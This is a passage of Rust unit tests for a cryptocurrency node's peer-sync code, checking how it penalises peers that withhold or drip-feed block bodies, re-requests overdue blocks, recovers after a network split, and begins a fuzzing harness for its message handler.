            !g.peers[&7].requested_bodies.contains_key(&overdue),
            "the overdue body left its in-flight set, to be asked elsewhere"
        );
    }

    /// Round 4 of red-team campaign 9: headers announced past our tip with
    /// no body ever delivered behind them back no height; a peer that keeps
    /// delivering keeps its claim.
    #[test]
    fn a_claim_with_no_body_behind_it_falls_at_the_body_deadline() {
        let (_a, b) = node_pair();
        let _liar = established_peer(&b, 7);
        let _slow = established_peer(&b, 8);
        // A machine started less than a minute ago cannot go back that far
        // (Windows: an instant counts from the boot).
        let Some(long_ago) = Instant::now().checked_sub(BODY_TIMEOUT + Duration::from_secs(1))
        else {
            return;
        };
        {
            let mut g = b.shared.lock().unwrap();
            for (id, h) in [(7u64, 3u8), (8, 4)] {
                let p = g.peers.get_mut(&id).unwrap();
                p.start_height = 1_000_000;
                p.requested_bodies.insert(Hash256([h; 32]), long_ago);
            }
            g.peers.get_mut(&7).unwrap().last_delivered = long_ago;
            g.peers.get_mut(&8).unwrap().last_delivered = Instant::now();
        }
        b.maintain_peers();
        let g = b.shared.lock().unwrap();
        assert_eq!(
            g.peers[&7].start_height,
            g.chain.height(),
            "nothing delivered"
        );
        assert_eq!(g.peers[&8].start_height, 1_000_000, "still delivering");
    }

    /// Finding 12: a peer that answers every transaction we ask for but never
    /// a block body is charged with withholding after a few rounds. Before,
    /// each answered transaction counted as a delivery, and the peer delayed
    /// every block by `BODY_TIMEOUT` for as long as it liked.
    #[test]
    fn a_peer_that_serves_transactions_but_no_body_is_charged() {
        let (_a, b) = node_pair();
        let _w = established_peer(&b, 7);
        let _other = established_peer(&b, 8);
        for round in 0..MAX_BODY_OVERDUE_ROUNDS {
            let mut g = b.shared.lock().unwrap();
            let p = g.peers.get_mut(&7).unwrap();
            p.requested_bodies.insert(
                Hash256([10 + round; 32]),
                Instant::now() - BODY_TIMEOUT - Duration::from_secs(1),
            );
            // It answered a transaction request a moment ago.
            p.last_delivered = Instant::now();
            drop(g);
            b.maintain_peers();
        }
        assert_eq!(
            b.shared.lock().unwrap().peers[&7].ban_score,
            MISCONDUCT_BODY_WITHHELD,
            "a peer that never delivers a body is charged, transactions or not"
        );
    }

    /// Who confirms what this node has is counted among those it called, by
    /// address group, with one it knew before; and it is said only when it
    /// lasts.
    #[test]
    fn few_sources_are_said_only_when_it_lasts() {
        let (_a, b) = node_pair();
        let after = |n: &Node, peers: &str| {
            n.maintain_peers();
            let mut g = n.shared.lock().unwrap();
            let fresh = g.few_since.is_some_and(|t| t.elapsed() < FEW_SOURCES_AFTER);
            let few = g.few_since.is_some();
            assert_eq!(few, fresh, "{peers}: said at once");
            let long_ago = Instant::now().checked_sub(FEW_SOURCES_AFTER)?;
            g.few_since = g.few_since.map(|_| long_ago);
            drop(g);
            n.maintain_peers();
            let said = n.few_sources();
            n.shared.lock().unwrap().few_since = None;
            Some((few, said))
        };
        let Some(alone) = after(&b, "nobody") else {
            return; // A machine just started cannot go back that far.
        };
        assert_eq!(alone, (true, true));
        let _one = established_peer(&b, 7);
        let _two = established_peer(&b, 8);
        assert_eq!(after(&b, "two strangers"), Some((true, true)));
        let addr = b.shared.lock().unwrap().peers[&7].addr;
        b.note_entry_point(addr);
        assert_eq!(after(&b, "an entry point"), Some((false, false)));
        b.shared.lock().unwrap().peers.get_mut(&8).unwrap().outbound = false;
        assert_eq!(after(&b, "one of them called in"), Some((true, true)));

        // Known from before this start instead.
        let (_a, b) = node_pair();
        let _one = established_peer(&b, 7);
        let _two = established_peer(&b, 8);
        let addr = crate::wire::NetAddr {
            ip: [203, 0, 113, 7],
            port: 21121,
            last_seen: unix_now(),
        };
        b.shared.lock().unwrap().peers.get_mut(&7).unwrap().addr =
            SocketAddr::from((addr.ip, addr.port));
        assert_eq!(after(&b, "two strangers"), Some((true, true)));
        b.seed_address_entries(&[crate::addr::AddrEntry {
            addr,
            last_success: unix_now(),
            failures: 0,
        }]);
        assert_eq!(after(&b, "one known"), Some((false, false)));
    }

    /// The same with compact blocks it never completes: none counts as the body
    /// it stands for. An honest peer's are completed, and count then.
    #[test]
    fn a_peer_that_never_completes_its_compact_blocks_is_charged() {
        let (a, b) = node_pair();
        let _w = established_peer(&b, 7);
        let _other = established_peer(&b, 8);
        crate::net::tests_util::mine_locally(&a, 1);
        let body = a.with_chain(|c| c.block_at(1).unwrap());
        let bid = body.header.block_id();
        // Rebuilt at once, and not the body of its header: the whole block is
        // asked for, and never comes.
        let mut bad = body.clone();
        bad.transactions.push(bad.transactions[0].clone());
        bad.transactions[1].lock_time += 1;
        let mut compact = CompactBlock::from_block(&body, 7);
        compact.prefilled[0].1 = bad.transactions[1].clone();
        for _ in 0..MAX_BODY_OVERDUE_ROUNDS {
            let mut g = b.shared.lock().unwrap();
            let p = g.peers.get_mut(&7).unwrap();
            p.requested_bodies.insert(bid, Instant::now());
            drop(g);
            assert!(b.handle(7, Message::CmpctBlock(Box::new(compact.clone()))));
            let mut g = b.shared.lock().unwrap();
            let p = g.peers.get_mut(&7).unwrap();
            let overdue = Instant::now() - BODY_TIMEOUT - Duration::from_secs(1);
            *p.requested_bodies.get_mut(&bid).expect("still awaited") = overdue;
            drop(g);
            b.maintain_peers();
        }
        let score = |n: &Node| n.shared.lock().unwrap().peers[&7].ban_score;
        assert_eq!(score(&b), MISCONDUCT_BODY_WITHHELD);
        // The right one is a delivery.
        b.shared
            .lock()
            .unwrap()
            .peers
            .get_mut(&7)
            .unwrap()
            .body_overdue_rounds = 2;
        b.shared
            .lock()
            .unwrap()
            .peers
            .get_mut(&7)
            .unwrap()
            .requested_bodies
            .insert(bid, Instant::now());
        let right = CompactBlock::from_block(&body, 7);
        assert!(b.handle(7, Message::CmpctBlock(Box::new(right))));
        assert_eq!(b.height(), 1);
        assert_eq!(b.shared.lock().unwrap().peers[&7].body_overdue_rounds, 0);
    }

    /// What finding 12 must not undo (the L1-B partition): a peer whose bodies
    /// arrive late, on a saturated link, is never charged — each late body
    /// shows it delivers.
    #[test]
    fn a_peer_whose_bodies_arrive_late_is_never_charged() {
        let (a, b) = node_pair();
        let _slow = established_peer(&b, 7);
        let _other = established_peer(&b, 8);
        let rounds = 2 * MAX_BODY_OVERDUE_ROUNDS as u64;
        crate::net::tests_util::mine_locally(&a, rounds as usize);
        for h in 1..=rounds {
            let body = a.with_chain(|c| c.block_at(h).unwrap());
            {
                let mut g = b.shared.lock().unwrap();
                let p = g.peers.get_mut(&7).unwrap();
                p.requested_bodies.insert(
                    body.header.block_id(),
                    Instant::now() - BODY_TIMEOUT - Duration::from_secs(1),
                );
                p.last_delivered = Instant::now();
            }
            b.maintain_peers();
            // The overdue body arrives after all, late.
            assert!(b.handle(7, Message::Block(Box::new(body))));
        }
        assert_eq!(
            b.shared.lock().unwrap().peers[&7].ban_score,
            0,
            "a peer that delivers its bodies late is not a withholder"
        );
    }

    /// A peer that delivered nothing we asked for within the window is charged
    /// with withholding — a genuine withholder is still removed.
    #[test]
    fn a_peer_that_answers_nothing_is_charged_with_withholding() {
        let (_a, b) = node_pair();
        let _slow = established_peer(&b, 7);
        let _other = established_peer(&b, 8);
        let old = Instant::now() - BODY_TIMEOUT - Duration::from_secs(5);
        {
            let mut g = b.shared.lock().unwrap();
            let p = g.peers.get_mut(&7).unwrap();
            p.requested_bodies.insert(Hash256([3u8; 32]), old);
            p.last_delivered = old; // nothing delivered within the window
        }
        b.maintain_peers();
        assert_eq!(
            b.shared.lock().unwrap().peers[&7].ban_score,
            MISCONDUCT_BODY_WITHHELD,
            "a peer that answers nothing is charged with withholding"
        );
    }

    /// Notes a body requested from peer `id` past its deadline.
    fn overdue_body(n: &Node, id: u64, body: Hash256, delivered: Instant) {
        let mut g = n.shared.lock().unwrap();
        let p = g.peers.get_mut(&id).unwrap();
        p.requested_bodies
            .insert(body, Instant::now() - BODY_TIMEOUT - Duration::from_secs(1));
        p.last_delivered = delivered;
    }

    fn score(n: &Node, id: u64) -> Option<(u32, u8)> {
        let g = n.shared.lock().unwrap();
        g.peers
            .get(&id)
            .map(|p| (p.ban_score, p.body_overdue_rounds))
    }

    /// A body still arriving from its holder is not withheld: the sole peer
    /// of a node, sending it slowly, is neither charged nor counted a round.
    /// A frame naming another body is no excuse.
    #[test]
    fn a_body_in_transit_is_not_withholding() {
        let (_a, b) = node_pair();
        let _sole = established_peer(&b, 7);
        let body = Hash256([3u8; 32]);
        let long_ago = Instant::now() - BODY_TIMEOUT - Duration::from_secs(5);
        let rx = b.shared.lock().unwrap().peers[&7].rx.clone();
        rx.set_body(Some((body, Instant::now())));
        overdue_body(&b, 7, body, long_ago);
        b.maintain_peers();
        assert_eq!(score(&b, 7), Some((0, 0)), "a body in transit was charged");
        // The same while we are still handling one of its frames.
        rx.set_body(None);
        rx.set_busy(true);
        overdue_body(&b, 7, Hash256([4u8; 32]), long_ago);
        b.maintain_peers();
        assert_eq!(score(&b, 7), Some((0, 0)), "charged while we were busy");
        rx.set_busy(false);
        // A frame naming a body we did not ask it for.
        rx.set_body(Some((Hash256([9u8; 32]), Instant::now())));
        overdue_body(&b, 7, Hash256([5u8; 32]), long_ago);
        b.maintain_peers();
        assert_eq!(
            score(&b, 7),
            Some((MISCONDUCT_BODY_WITHHELD, 1)),
            "charged as before"
        );
    }

    /// The exemption of a body in transit has bounds: a frame announcing
    /// more than any block names no body, and one arriving for longer than
    /// `body_transit_max()` no longer exempts its sender, which is charged
    /// as before when it delivered nothing else.
    #[test]
    fn a_body_dripped_for_ever_is_charged() {
        let (a, b) = node_pair();
        crate::net::tests_util::mine_locally(&a, 1);
        let block = a.with_chain(|c| c.block_at(1).unwrap());
        let frame = Message::Block(Box::new(block.clone())).frame(magic_for(NETWORK));
        assert_eq!(body_in_frame(&frame), Some(block.header.block_id()));
        let mut huge = frame.clone();
        huge[16..20].copy_from_slice(&((BODY_FRAME_MAX + 1) as u32).to_le_bytes());
        assert_eq!(body_in_frame(&huge), None, "a frame larger than any block");

        let _sole = established_peer(&b, 7);
        let body = Hash256([3u8; 32]);
        let long_ago = Instant::now() - BODY_TIMEOUT - Duration::from_secs(5);
        let rx = b.shared.lock().unwrap().peers[&7].rx.clone();
        let started = |ago: Duration| Instant::now().checked_sub(ago).expect("clock");
        rx.set_body(Some((
            body,
            started(body_transit_max() - Duration::from_secs(5)),
        )));
        overdue_body(&b, 7, body, long_ago);
        b.maintain_peers();
        assert_eq!(score(&b, 7), Some((0, 0)), "within the bound");
        rx.set_body(Some((
            body,
            started(body_transit_max() + Duration::from_secs(5)),
        )));
        overdue_body(&b, 7, Hash256([4u8; 32]), long_ago);
        b.maintain_peers();
        assert_eq!(
            score(&b, 7),
            Some((MISCONDUCT_BODY_WITHHELD, 1)),
            "a body dripped for ever is no excuse"
        );
    }

    /// An instant `d` ago, if this machine has been up that long.
    fn ago(d: Duration) -> Option<Instant> {
        Instant::now().checked_sub(d)
    }

    /// A body past its deadline keeps its in-flight slot while its peer keeps
    /// delivering bodies: a slow peer gets no more requests piled behind the
    /// ones it is still sending. One that has delivered no body for
    /// `body_transit_max()` frees them, transactions or not, and so does a
    /// late body older than `late_hold()`.
    #[test]
    fn late_bodies_keep_their_slots_while_their_peer_delivers() {
        let (_a, b) = node_pair();
        let _p = established_peer(&b, 7);
        let mut g = b.shared.lock().unwrap();
        let Shared {
            ref chain,
            ref mut peers,
            ..
        } = *g;
        let p = peers.get_mut(&7).unwrap();
        p.start_height = chain.height() + 1_000;
        let late = |at: Instant| -> VecDeque<(Hash256, Instant)> {
            (0..MAX_BODIES_IN_FLIGHT as u8)
                .map(|i| (Hash256([100 + i; 32]), at))
                .collect()
        };
        let queue: Vec<Hash256> = (0..20u8).map(|i| Hash256([i + 1; 32])).collect();
        let asked = |p: &mut Peer| {
            p.requested_bodies.clear();
            p.bodies_to_request = queue.iter().copied().collect();
            let mut out = Vec::new();
            p.continue_sync(7, chain, &mut out, Instant::now(), true);
            out.len()
        };
        p.late_bodies = late(Instant::now());
        p.last_body_delivered = Instant::now();
        assert_eq!(asked(p), 0, "requests piled on a slow peer");
        // Transactions only: no body for longer than a transit.
        let Some(no_body) = ago(body_transit_max() + Duration::from_secs(1)) else {
            return;
        };
        p.last_body_delivered = no_body;
        p.last_delivered = Instant::now();
        assert_eq!(asked(p), MAX_BODIES_IN_FLIGHT, "slots held by transactions");
        // Bodies delivered, but these late ones waited too long.
        let Some(old) = ago(late_hold() + Duration::from_secs(1)) else {
            return;
        };
        p.last_body_delivered = Instant::now();
        p.late_bodies = late(old);
        assert_eq!(asked(p), MAX_BODIES_IN_FLIGHT, "slots held for ever");
    }

    /// A peer that serves the transactions we ask for and never a body does
    /// not pin its slots with late bodies: once it has delivered no body for
    /// `body_transit_max()`, it is asked for more, those go overdue, it is
    /// charged every `MAX_BODY_OVERDUE_ROUNDS` rounds and dropped, and the
    /// overdue bodies are asked from the other peer meanwhile.
    #[test]
    fn a_peer_serving_only_transactions_does_not_pin_its_slots() {
        let (_a, b) = node_pair();
        let _pin = established_peer(&b, 7);
        let other = established_peer(&b, 8);
        let (Some(no_body), Some(overdue)) = (
            ago(body_transit_max() + Duration::from_secs(1)),
            ago(BODY_TIMEOUT + Duration::from_secs(1)),
        ) else {
            return;
        };
        {
            let mut g = b.shared.lock().unwrap();
            let p = g.peers.get_mut(&7).unwrap();
            p.start_height = 1_000;
            p.late_bodies = (0..MAX_BODIES_IN_FLIGHT as u8)
                .map(|i| (Hash256([100 + i; 32]), Instant::now()))
                .collect();
            p.bodies_to_request = (0..200u8).map(|i| Hash256([i.max(1); 32])).collect();
            p.last_body_delivered = no_body;
        }
        let mut rounds = 0;
        while b.shared.lock().unwrap().peers.contains_key(&7) {
            rounds += 1;
            assert!(rounds <= 2 * MAX_BODY_OVERDUE_ROUNDS as usize + 1, "pinned");
            {
                let mut g = b.shared.lock().unwrap();
                let p = g.peers.get_mut(&7).unwrap();
                // A transaction we asked for, a moment ago, every round.
                p.last_delivered = Instant::now();
            }
            // The maintenance asks it for more bodies ...
            b.maintain_peers();
            let mut g = b.shared.lock().unwrap();
            let Some(p) = g.peers.get_mut(&7) else { break };
            assert!(!p.requested_bodies.is_empty(), "not asked for more");
            // ... which then go past their deadline.
            for at in p.requested_bodies.values_mut() {
                *at = overdue;
            }
            drop(g);
            b.maintain_peers();
        }
        // The other peer was asked for what the first withheld.
        assert!(
            !blocks_asked(&other).is_empty(),
            "the withheld bodies were not asked elsewhere"
        );
    }

    /// The whole blocks the node asked for from the peer behind `listener`
    /// (see `established_peer`).
    fn blocks_asked(listener: &TcpListener) -> Vec<Hash256> {
        use std::io::Read;
        let (mut s, _) = listener.accept().expect("accept");
        let _ = s.set_read_timeout(Some(Duration::from_secs(2)));
        let mut buf = Vec::new();
        let mut chunk = [0u8; 4096];
        while let Ok(k) = s.read(&mut chunk) {
            if k == 0 {
                break;
            }
            buf.extend_from_slice(&chunk[..k]);
        }
        let mut asked = Vec::new();
        let mut at = 0;
        while let Ok((m, used)) = Message::parse(&buf[at..], magic_for(NETWORK)) {
            if let Message::GetData(v) = m {
                asked.extend(
                    v.iter()
                        .filter(|i| i.kind == InvKind::Block)
                        .map(|i| i.hash),
                );
            }
            at += used;
        }
        asked
    }

    /// A body overdue from one peer is asked from another unless that one
    /// has it in flight, requested or late and still holding its slot: a
    /// late entry older than `late_hold()` no longer counts.
    #[test]
    fn a_re_request_skips_only_a_body_still_in_flight_elsewhere() {
        let (_a, b) = node_pair();
        let _holder = established_peer(&b, 7);
        let other = established_peer(&b, 8);
        let (Some(overdue), Some(old)) = (
            ago(BODY_TIMEOUT + Duration::from_secs(1)),
            ago(late_hold() + Duration::from_secs(1)),
        ) else {
            return;
        };
        let (young, aged) = (Hash256([3u8; 32]), Hash256([4u8; 32]));
        {
            let mut g = b.shared.lock().unwrap();
            let p = g.peers.get_mut(&7).unwrap();
            p.requested_bodies.insert(young, overdue);
            p.requested_bodies.insert(aged, overdue);
            let o = g.peers.get_mut(&8).unwrap();
            o.late_bodies.push_back((young, Instant::now()));
            o.late_bodies.push_back((aged, old));
        }
        b.maintain_peers();
        assert_eq!(blocks_asked(&other), vec![aged]);
    }

    /// Catching up from a peer, a block it announces is not asked for, nor
    /// queued: it lies far above our chain and would come as an orphan. One
    /// more batch of headers is asked once the current one is in. Near its
    /// height, an announcement is asked for as before.
    #[test]
    fn an_announcement_far_above_us_waits_for_the_headers() {
        let (_a, b) = node_pair();
        let _p = established_peer(&b, 7);
        let tip = Hash256([9u8; 32]);
        let announce = || {
            Message::Inv(vec![InvItem {
                kind: InvKind::CompactBlock,
                hash: tip,
            }])
        };
        b.shared
            .lock()
            .unwrap()
            .peers
            .get_mut(&7)
            .unwrap()
            .start_height = MAX_BODIES_IN_FLIGHT as u64 + 100;
        assert!(b.handle(7, announce()));
        {
            let g = b.shared.lock().unwrap();
            let p = &g.peers[&7];
            assert!(p.requested_bodies.is_empty(), "an orphan asked for");
            assert!(p.bodies_to_request.is_empty(), "an orphan queued");
            // Nothing else to fetch: the headers for it are asked at once.
            assert_eq!(p.expected_headers, 1, "no batch of headers asked for it");
            assert!(!p.headers_owed);
        }
        b.shared
            .lock()
            .unwrap()
            .peers
            .get_mut(&7)
            .unwrap()
            .start_height = 3;
        assert!(b.handle(7, announce()));
        assert!(b.shared.lock().unwrap().peers[&7]
            .requested_bodies
            .contains_key(&tip));
    }

    /// The headers owed for an announcement skipped while a request was
    /// outstanding survive its reply, a short final batch: they are asked
    /// once that batch is in. Before, the reply cleared the mark, and the
    /// node said it was synced, behind, until the next announcement.
    #[test]
    fn an_announcement_during_the_last_batch_is_asked_after_it() {
        let (a, b) = node_pair();
        let _p = established_peer(&b, 7);
        crate::net::tests_util::mine_locally(&a, 3);
        let blocks: Vec<Block> = (1..=3)
            .map(|h| a.with_chain(|c| c.block_at(h).unwrap()))
            .collect();
        {
            let mut g = b.shared.lock().unwrap();
            let p = g.peers.get_mut(&7).unwrap();
            p.start_height = 1_000;
            // Our request for headers, outstanding.
            p.note_sent(
                &Message::GetHeaders {
                    locator: Vec::new(),
                    stop: Hash256::ZERO,
                },
                Instant::now(),
            );
        }
        // A block announced meanwhile, far above us.
        assert!(b.handle(
            7,
            Message::Inv(vec![InvItem {
                kind: InvKind::CompactBlock,
                hash: Hash256([9u8; 32]),
            }])
        ));
        assert_eq!(b.shared.lock().unwrap().peers[&7].expected_headers, 1);
        // The reply: the last three blocks it had when it answered.
        let headers = blocks.iter().map(|b| b.header).collect();
        assert!(b.handle(7, Message::Headers(headers)));
        for blk in blocks {
            assert!(b.handle(7, Message::Block(Box::new(blk))));
        }
        assert_eq!(b.height(), 3);
        let g = b.shared.lock().unwrap();
        assert_eq!(
            g.peers[&7].expected_headers, 1,
            "the headers owed for the announcement were never asked"
        );
    }

    /// A second call while a request for headers is outstanding sends no
    /// other: its reply would come beyond those expected, and an honest
    /// peer would be charged with headers nobody asked for.
    #[test]
    fn no_second_request_for_headers_while_one_is_outstanding() {
        let (_a, b) = node_pair();
        let _p = established_peer(&b, 7);
        let mut g = b.shared.lock().unwrap();
        let Shared {
            ref chain,
            ref mut peers,
            ..
        } = *g;
        let p = peers.get_mut(&7).unwrap();
        p.more_expected = true;
        let asks = |out: &[Outgoing]| {
            out.iter()
                .filter(|o| matches!(o.message, Message::GetHeaders { .. }))
                .count()
        };
        let mut out = Vec::new();
        p.continue_sync(7, chain, &mut out, Instant::now(), false);
        assert_eq!(asks(&out), 1);
        p.note_sent(&out[0].message, Instant::now());
        p.headers_owed = true;
        let mut out = Vec::new();
        p.continue_sync(7, chain, &mut out, Instant::now(), true);
        assert_eq!(asks(&out), 0, "a second request while one is outstanding");
        assert!(p.headers_owed, "the mark was lost");
    }

    /// A body asked from two peers and brought by one is still a delivery
    /// when the other sends it, after a maintenance round: two entry points
    /// sending the same blocks over slow links, the one a few seconds behind
    /// was never credited, and was dropped as withholding.
    #[test]
    fn a_body_brought_by_another_peer_is_still_a_delivery() {
        let (a, b) = node_pair();
        let _first = established_peer(&b, 7);
        let _second = established_peer(&b, 8);
        crate::net::tests_util::mine_locally(&a, 1);
        let block = a.with_chain(|c| c.block_at(1).unwrap());
        let bid = block.header.block_id();
        let Some(long_ago) = ago(Duration::from_secs(30)) else {
            return;
        };
        {
            let mut g = b.shared.lock().unwrap();
            for id in [7, 8] {
                let p = g.peers.get_mut(&id).unwrap();
                p.requested_bodies.insert(bid, Instant::now());
                p.last_delivered = long_ago;
            }
        }
        assert!(b.handle(7, Message::Block(Box::new(block.clone()))));
        assert_eq!(b.height(), 1);
        b.maintain_peers();
        assert!(b.handle(8, Message::Block(Box::new(block))));
        let g = b.shared.lock().unwrap();
        assert!(
            g.peers[&8].last_delivered > long_ago,
            "the second copy counted as no delivery"
        );
        assert!(g.peers[&8].late_bodies.is_empty());
    }

    /// A body that comes back as `cmpctblock` then `blocktxn` is delivered
    /// by the `blocktxn` that completes it, not only by the announcement.
    #[test]
    fn a_body_completed_by_blocktxn_counts_as_delivered() {
        let (a, b) = node_pair();
        let _p = established_peer(&b, 7);
        crate::net::tests_util::mine_locally(&a, 1);
        let block = a.with_chain(|c| c.block_at(1).unwrap());
        let bid = block.header.block_id();
        let Some(long_ago) = Instant::now().checked_sub(Duration::from_secs(120)) else {
            return;
        };
        {
            let mut g = b.shared.lock().unwrap();
            let p = g.peers.get_mut(&7).unwrap();
            // Asked for, gone overdue, announced, its transactions requested.
            p.late_bodies.push_back((bid, Instant::now()));
            p.last_delivered = long_ago;
            p.body_overdue_rounds = 2;
            p.pending
                .insert(bid, (CompactBlock::from_block(&block, 1), Vec::new()));
        }
        assert!(b.handle(
            7,
            Message::BlockTxn {
                block: bid,
                txs: Vec::new()
            }
        ));
        assert_eq!(b.height(), 1, "the block was rebuilt");
        let g = b.shared.lock().unwrap();
        let p = &g.peers[&7];
        assert!(p.last_delivered > long_ago, "the delivery was not seen");
        assert_eq!(p.body_overdue_rounds, 0);
        assert!(p.late_bodies.is_empty());
    }

    /// The only peer of a poorly connected node is not charged for a late
    /// body while it keeps answering our requests. Up to 0.6.4 it was charged
    /// because no other peer existed, and a hub with one to three peers
    /// dropped the very peers that were delivering to it.
    #[test]
    fn the_only_peer_is_not_charged_while_it_delivers() {
        let (_a, b) = node_pair();
        let _sole = established_peer(&b, 7);
        overdue_body(&b, 7, Hash256([3u8; 32]), Instant::now());
        b.maintain_peers();
        assert_eq!(score(&b, 7).map(|s| s.0), Some(0));
    }

    /// The only peer is still charged when it answers nothing, and dropped
    /// at the second round.
    #[test]
    fn the_only_peer_is_charged_when_it_answers_nothing() {
        let (_a, b) = node_pair();
        let _sole = established_peer(&b, 7);
        let long_ago = Instant::now() - BODY_TIMEOUT - Duration::from_secs(5);
        overdue_body(&b, 7, Hash256([3u8; 32]), long_ago);
        b.maintain_peers();
        assert_eq!(score(&b, 7).map(|s| s.0), Some(MISCONDUCT_BODY_WITHHELD));
        overdue_body(&b, 7, Hash256([4u8; 32]), long_ago);
        assert_eq!(b.maintain_peers(), 1);
        assert_eq!(score(&b, 7), None, "dropped");
    }

    /// Finding 12 with a single peer: one that serves transactions but never
    /// a body is still charged every `MAX_BODY_OVERDUE_ROUNDS` rounds.
    #[test]
    fn the_only_peer_that_serves_no_body_is_charged() {
        let (_a, b) = node_pair();
        let _sole = established_peer(&b, 7);
        for round in 0..MAX_BODY_OVERDUE_ROUNDS {
            overdue_body(&b, 7, Hash256([10 + round; 32]), Instant::now());
            b.maintain_peers();
        }
        assert_eq!(score(&b, 7).map(|s| s.0), Some(MISCONDUCT_BODY_WITHHELD));
    }

    /// Only what we asked for marks a peer as answering: an unrequested
    /// transaction does not, a requested one does.
    #[test]
    fn only_what_we_asked_for_marks_a_peer_as_answering() {
        let (_a, b) = node_pair();
        let _s = established_peer(&b, 7);
        let tx = Transaction {
            version: 1,
            inputs: vec![crate::tx::TxIn::coinbase(vec![9])],
            outputs: Vec::new(),
            lock_time: 0,
        };
        let old = Instant::now() - Duration::from_secs(120);
        b.shared
            .lock()
            .unwrap()
            .peers
            .get_mut(&7)
            .unwrap()
            .last_delivered = old;
        // A transaction we never asked for.
        let _ = b.handle(7, Message::Tx(Box::new(tx.clone())));
        assert_eq!(
            b.shared.lock().unwrap().peers[&7].last_delivered,
            old,
            "a transaction we never requested is no sign the peer is answering"
        );
        // The same transaction, now requested.
        b.shared
            .lock()
            .unwrap()
            .peers
            .get_mut(&7)
            .unwrap()
            .requested_txs
            .insert(tx.txid(), Instant::now());
        let _ = b.handle(7, Message::Tx(Box::new(tx)));
        assert!(
            b.shared.lock().unwrap().peers[&7].last_delivered > old,
            "a transaction we requested marks the peer as answering"
        );
    }

    /// A requested block whose parent we do not know makes us ask that peer
    /// for headers (one outstanding), so a split branch is discovered instead
    /// of being parked and forgotten.
    #[test]
    fn an_announcement_on_an_unknown_branch_triggers_a_headers_request() {
        let (a, b) = node_pair();
        let _s = established_peer(&b, 7);
        crate::net::tests_util::mine_locally(&a, 2);
        let b2 = a.with_chain(|c| c.block_at(2).unwrap());
        b.shared
            .lock()
            .unwrap()
            .peers
            .get_mut(&7)
            .unwrap()
            .requested_bodies
            .insert(b2.header.block_id(), Instant::now());
        let _ = b.handle(
            7,
            Message::CmpctBlock(Box::new(CompactBlock::from_block(&b2, 1))),
        );
        let g = b.shared.lock().unwrap();
        assert_eq!(
            g.peers[&7].expected_headers, 1,
            "an unknown-parent block makes us ask the peer for headers"
        );
        assert_eq!(b.stats.compacts_parked.load(Ordering::Relaxed), 1);
    }

    /// Two halves that diverged while split converge on one tip once
    /// reconnected: the announcement of an unknown-branch tip drives a headers
    /// request, which drives the normal sync, which fetches and connects the
    /// missing blocks and reorganizes onto the heavier branch.
    #[test]
    fn two_partitioned_halves_converge_after_reconnecting() {
        let (a, b) = node_pair();
        // Each half mined its own branch, with a distinct miner so the branches
        // really differ; A's is heavier by one block.
        let mine_as = |n: &Node, count: usize, miner: u8| {
            for _ in 0..count {
                let blk = n
                    .with_chain(|c| {
                        let t = c.tip().time + TARGET_BLOCK_SECS;
                        c.mine_block(
                            Hash256([miner; 32]),
                            SchemeId::LamportOts,
                            &[],
                            t,
                            5_000_000,
                        )
                    })
                    .expect("mining");
                n.with_chain(|c| c.connect(&blk, blk.header.time + 1).expect("local"));
            }
        };
        mine_as(&a, 4, 0xAA);
        mine_as(&b, 3, 0xBB);
        assert_ne!(a.tip_id(), b.tip_id(), "the halves diverged");

        let _s = established_peer(&b, 7);
        let a_blocks: Vec<Block> =
            a.with_chain(|c| (1..=4).map(|h| c.block_at(h).unwrap()).collect());
        let a_tip = a_blocks[3].clone();

        // A announces its tip; B requests the body.
        let _ = b.handle(
            7,
            Message::Inv(vec![InvItem {
                kind: InvKind::CompactBlock,
                hash: a_tip.header.block_id(),
            }]),
        );
        // The body's parent is unknown: B parks it and asks A for headers.
        let _ = b.handle(
            7,
            Message::CmpctBlock(Box::new(CompactBlock::from_block(&a_tip, 1))),
        );
        assert_eq!(
            b.shared.lock().unwrap().peers[&7].expected_headers,
            1,
            "B asked A for headers on the unknown branch"
        );
        // A replies with its branch's headers, then serves the bodies.
        let headers: Vec<crate::block::BlockHeader> =
            a_blocks.iter().map(|blk| blk.header).collect();
        let _ = b.handle(7, Message::Headers(headers));
        for blk in &a_blocks {
            let _ = b.handle(7, Message::Block(Box::new(blk.clone())));
        }
        assert_eq!(b.height(), 4, "B followed the heavier branch");
        assert_eq!(
            b.tip_id(),
            a.tip_id(),
            "the two halves converged on one tip"
        );
    }
}

/// Handler fuzzing: `handle` fed structured, hostile messages, over several
/// interleaved peers, with the module's bounds checked after every step.
///
/// The decoder fuzzing (`tests/fuzz_decoders.rs`) stops at `parse`; here we
/// start from already-decoded messages, with fields chosen to land on the
/// edges: limits off by one, huge counts that the decoder still accepts,
/// headers with real work chained onto the tip, and from time to time a real
/// valid block so that the chain advances and honest progress gets tested
/// too.
///
/// Reproducible: `Q21_FUZZ_SEED` sets the starting seed, `Q21_FUZZ_SEEDS` the
/// number of seeds, `Q21_FUZZ_ITERATIONS` the number of messages per seed. On
/// failure, the seed and the step are printed.
#[cfg(test)]
mod tests_handler_fuzz {
    use super::*;
    use crate::amount::Amount;
    use crate::block::BlockHeader;
    use crate::chain::genesis_block;
    use crate::sig::SchemeId;
    use crate::tx::{OutPoint, TxIn, TxOut, Witness};
    use crate::wire::NetAddr;
    use std::collections::BTreeMap;
    use std::net::TcpListener;

    const NETWORK: Network = Network::Regtest;

    /// Generous threshold for a single `handle`: far beyond anything an honest
    /// message requires, it only serves to bring out a lock held abnormally
    /// long.
    const HANDLE_THRESHOLD: Duration = Duration::from_secs(2);

    /// splitmix64: dependency-free, reproducible.
    struct Prng(u64);

    impl Prng {
        fn next_u64(&mut self) -> u64 {
            self.0 = self.0.wrapping_add(0x9E37_79B9_7F4A_7C15);
            let mut z = self.0;
            z = (z ^ (z >> 30)).wrapping_mul(0xBF58_476D_1CE4_E5B9);
            z = (z ^ (z >> 27)).wrapping_mul(0x94D0_49BB_1331_11EB);
            z ^ (z >> 31)
        }
        /// Integer in `[0, n)`, `n > 0`.
        fn below(&mut self, n: u64) -> u64 {
            self.next_u64() % n.max(1)
        }
        fn one_in(&mut self, n: u64) -> bool {
            self.below(n) == 0
        }
        fn hash(&mut self) -> Hash256 {
            let mut o = [0u8; 32];
            for c in o.chunks_mut(8) {
                c.copy_from_slice(&self.next_u64().to_le_bytes());
            }
            Hash256(o)
        }
        fn bytes(&mut self, n: usize) -> Vec<u8> {
            (0..n).map(|_| self.next_u64() as u8).collect()
        }
        /// Fewer than `bound` arbitrary bytes.
        fn bytes_up_to(&mut self, bound: u64) -> Vec<u8> {
            let n = self.below(bound) as usize;
            self.bytes(n)
        }
        /// A u64 value on the edges: zero, one, maximum, neighbors, or
        /// arbitrary.
